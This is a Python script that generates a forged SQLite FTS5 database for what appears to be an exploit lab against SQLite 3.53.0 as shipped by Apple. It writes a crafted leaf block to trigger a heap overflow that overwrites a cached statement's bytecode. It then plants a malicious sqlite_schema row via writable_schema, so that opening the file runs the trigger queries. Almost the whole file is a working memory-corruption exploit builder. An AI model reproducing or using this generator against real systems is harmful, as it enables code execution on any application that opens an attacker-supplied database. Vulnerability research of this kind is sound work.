#!/usr/bin/env python3
"""gen.py <out.db> <cli> [--p1 4] [--twice] [--halt] [--naive]

Build the forged FTS5 database for the apple-frame lab with a SQLite 3.53.0
CLI <cli> (same source generation as Apple 27.3, see RAPPORT.md):
  1. base DB: FTS5 table ft(c0..c159, detail=column), one row 'apple', then
     ft_data block id BASE+1 replaced by the forged leaf whose poslist is
     the input chunk built by apple_model.py (output stream S = 2048 o,
     Apple geometry: 1024 out + 1024 over the aOp/apCsr/aVar block).
  2. <out.db>_vac.db: copy + view pwn + forged sqlite_schema row running
     CREATE TABLE IF NOT EXISTS pwn AS <SELECT> (the 10/12/2026 smuggling
     technique used by agents/aop-0112); <SELECT> is two MATCH on UNION ALL.
"""
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import apple_model  # noqa: E402

BASE = 137438953472  # 0x2000000000: FTS5_SEGMENT_ROWID(segid=1, pgno=0) base


def sql_varint(v):
    return apple_model.putvarint_signed(v)


def leaf_block(poslist):
    """Forged FTS5 leaf block with one term (FTS5_MAIN_PREFIX '0' + 'apple')."""
    npos = len(poslist)
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + sql_varint(nsz) + poslist
    szleaf = 4 + len(body)
    block = szleaf.to_bytes(4, "big") + body + b"\x04"
    return block


def col_names(ncol):
    """Short, case-insensitively unique FTS5 column names (1-2 chars):
    a..z, _, then aa..fz.  Keeps the forged CREATE TABLE AS SELECT SQL
    text short (~700 o instead of ~975 o) so its zSql copy no longer sits
    in the 1024-byte XZone bin between `out` and pIdxSelect's aOp."""
    base = "abcdefghijklmnopqrstuvwxyz_"
    names = list(base[:min(ncol, len(base))])
    k = 0
    while len(names) < ncol:
        names.append(chr(ord('a') + k // 26) + chr(ord('a') + k % 26))
        k += 1
    return names


def colset_clause(C, names):
    return "{" + " ".join(names[i] for i in sorted(C)) + "}"


def match_select(C, names, twice=False):
    """1st arm: MATCH with the long colset (drives the Issue 4 overflow).
    2nd arm: plain MATCH 'apple' without column filter (pColset=0 ->
    fts5PoslistCallback, no amplification, NO second overflow) but it
    still calls fts5SegIterSeekInit -> bind/step of the cached pIdxSelect
    whose aOp was overwritten -> executes the forged frame."""
    m = "ft MATCH '%s : apple'" % colset_clause(C, names)
    sel = "SELECT rowid FROM ft WHERE " + m
    if twice:
        sel += " UNION ALL SELECT rowid FROM ft WHERE ft MATCH 'apple'"
    return sel


def build(db, cli, ncol=apple_model.NCOL, p1=2, twice=False,
          verbose=True, mode="int", naive=False, fake_db=apple_model.FAKE_DB):
    d = apple_model.design(fake_db=fake_db, p1_val=p1, mode=mode, naive=naive,
                           ncol=ncol)
    C = d["C"]
    inp = d["input"]
    assert max(C) < ncol, (max(C), ncol)
    assert len(inp) <= 1016, len(inp)
    block = leaf_block(inp)
    cols = col_names(ncol)
    sel = match_select(C, cols, twice)
    create = "CREATE VIRTUAL TABLE ft USING fts5(%s, detail=column);" % ", ".join(cols)
    ins = "INSERT INTO ft VALUES(%s);" % ", ".join(["'apple'"] * ncol)
    if os.path.exists(db):
        os.remove(db)
    sql = "\n".join([
        ".bail off",
        ".open '%s'" % db,
        ".dbconfig defensive off",
        create,
        ins,
        "UPDATE ft_data SET block = X'%s' WHERE id = %d;" % (block.hex(), BASE + 1),
    ]) + "\n"
    r = subprocess.run([cli], input=sql, text=True, capture_output=True)
    if r.returncode != 0:
        raise RuntimeError("build base rc=%d: %s %s" % (r.returncode, r.stdout[-300:], r.stderr[-300:]))
    r = subprocess.run([cli, db, "SELECT length(block) FROM ft_data WHERE id=%d;" % (BASE + 1)],
                       text=True, capture_output=True)
    if r.stdout.strip() != str(len(block)):
        raise RuntimeError("block check failed: %r %r" % (r.stdout, r.stderr))
    vac = db + "_vac.db"
    shutil.copyfile(db, vac)
    trap = "\n".join([
        ".dbconfig defensive off",
        "CREATE VIEW pwn AS SELECT 1 AS z;",
        "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
        "'table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS %s');"
        % sel.replace("'", "''"),
        "PRAGMA writable_schema=RESET;",
    ]) + "\n"
    r = subprocess.run([cli, vac], input=trap, text=True, capture_output=True)
    if verbose:
        print("gen: %s (%d o) + %s ; poslist=%d o ; leaf=%d o ; C=%d cols (max c%d) ; a=%d v0=%d"
              % (db, os.path.getsize(db), vac, len(inp), len(block), len(C), max(C),
                 d["a"], d["v0"]))
        if r.returncode != 0 or r.stderr.strip():
            print("trap rc=%d stderr=%s" % (r.returncode, r.stderr.strip()[:300]))
    return {"db": db, "vac": vac, "design": d, "C": C, "input": inp,
            "block": block, "select": sel, "names": cols}


if __name__ == "__main__":
    out = sys.argv[1]
    cli = sys.argv[2]
    p1 = 2
    for i, a in enumerate(sys.argv[3:], 3):
        if a == "--p1":
            p1 = int(sys.argv[i + 1])
    resc = build(out, cli, p1=p1, twice="--twice" in sys.argv,
                 mode="halt" if "--halt" in sys.argv else "int",
                 naive="--naive" in sys.argv)
    print("select:", resc["select"][:100], "...")
